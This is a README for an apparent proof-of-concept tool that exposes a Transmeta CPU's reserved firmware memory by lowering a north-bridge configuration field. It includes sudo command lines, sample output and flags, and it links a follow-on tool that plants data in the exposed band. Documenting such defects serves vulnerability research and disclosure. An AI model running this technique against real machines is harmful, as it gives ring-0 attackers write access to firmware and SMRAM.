# Moving the boundary CMS hides behind

Code Morphing Software (CMS), the firmware that implements x86 on a Transmeta CPU, reserves a private slice of DRAM, and the north bridge at `00:00.0` holds its size in a 16-bit configuration field at offset `0x4c`, counted in 64 KiB units. Lowering it RAISES the top of memory [[`boundary-recompute.asm`](boundary-recompute.asm)], and the physical range between the old boundary and the new one — the band — answers guest reads and writes. One ring-0 configuration write does it, and the field returns to its shipped value at every boot. Shrinking the reservation is [a critical defect](../../vulnerabilities/README.md#cms-memory-and-smram-exposed-by-shrinking-the-reservation-critical), and the [warm-reset exposure](../../reset/README.md) builds on this write.

```sh
$ sudo python poc/tom-shrink/tom-shrink
$ sudo python poc/tom-shrink/tom-shrink --expose 0x0080
$ sudo python poc/tom-shrink/tom-shrink --expose 0x0080 --hold
$ sudo python poc/tom-shrink/tom-shrink --restore 0x0180
```

With no `--expose` it reads the two registers. `0x4c` declares the reservation; `0x4a` is the boundary itself, in the same 64 KiB units, and reading it is what places the band — on CMS 4.5.2:

```text
north bridge 0000:00:00.0: Transmeta 0x1279:0x0395
0x4c = 0x0180 -> 24 MiB reserved; 0x4a = 0x3e80 -> the boundary is at 0x3e800000, so installed DRAM tops at 0x40000000
    /proc/iomem tops out at 0x3e7d0000, 192 KiB below the boundary: the range between them is not labeled System RAM, and the register is what places the band
nothing written. --expose FIELD shrinks the reservation and probes the band
```

The operating system's own memory map stops 192 KiB short of the boundary, so a band computed from `/proc/iomem` would sit 192 KiB low.

`--expose FIELD` writes the field, reads `0x4a` again, samples the band between the two boundaries, and restores the field; an exception part-way through does not leave the part shrunk. A smaller reservation *raises* the top of memory, and the band is what lies between the old boundary and the new one:

```text
0x4c := 0x0080 -> 8 MiB reserved
  0x4a = 0x3f80 -> the band 0x3e800000-0x3f7fffff (16 MiB) is now guest DRAM
    sampled through mmap
    1024 bytes sampled, 11 distinct value(s)
      0x00  960  (93.8%)
      0xff  31  (3.0%)
      0x9c  4  (0.4%)
      0xaa  4  (0.4%)
0x4c restored to 0x0180, reads back 0x0180
```

`--hold` leaves it shrunk for a tool that then works in the band, which is how [`resume-plant`](../resume-plant/README.md) is run. `--restore FIELD` is the recovery path for a part left shrunk by a crash.

| field value | reservation | boundary | what becomes guest DRAM |
|---|---|---|---|
| `0x0180` | 24 MiB | `0x3e800000` | — |
| `0x0100` | 16 MiB | `0x3f000000` | 8 MiB |
| `0x0080` | 8 MiB | `0x3f800000` | 16 MiB |

## Usage

| flag | what it does |
|---|---|
| `--expose FIELD` | write the field, re-read the boundary, sample the band, restore the field |
| `--hold` | leave it shrunk for a tool that works in the band |
| `--restore FIELD` | the recovery path for a part left shrunk by a crash |
| `--samples N` | how many 16-byte samples to take across the band; the default is 64, or 1024 bytes |
| `--device`, `--mem` | the north bridge's PCI address and the physical-memory device |

The exposure makes the band writable, which is what the [resume-descriptor plant](../resume-plant/README.md) needs. On a kernel built with `CONFIG_STRICT_DEVMEM` the mapping answers where the read does not, and the sample prints which one did.

It writes one configuration field, and it refuses to run against a device whose vendor ID is not Transmeta's `0x1279`, naming what it found instead.

## Annotated listings

- [`boundary-recompute.asm`](boundary-recompute.asm): Recomputes the memory boundary from the change in the reservation size

[Back to the proofs](../README.md) | [Back to the overview](../../README.md)

## AI disclaimer

LLMs generated this file from project research notes, which is what passes for documentation in this project.
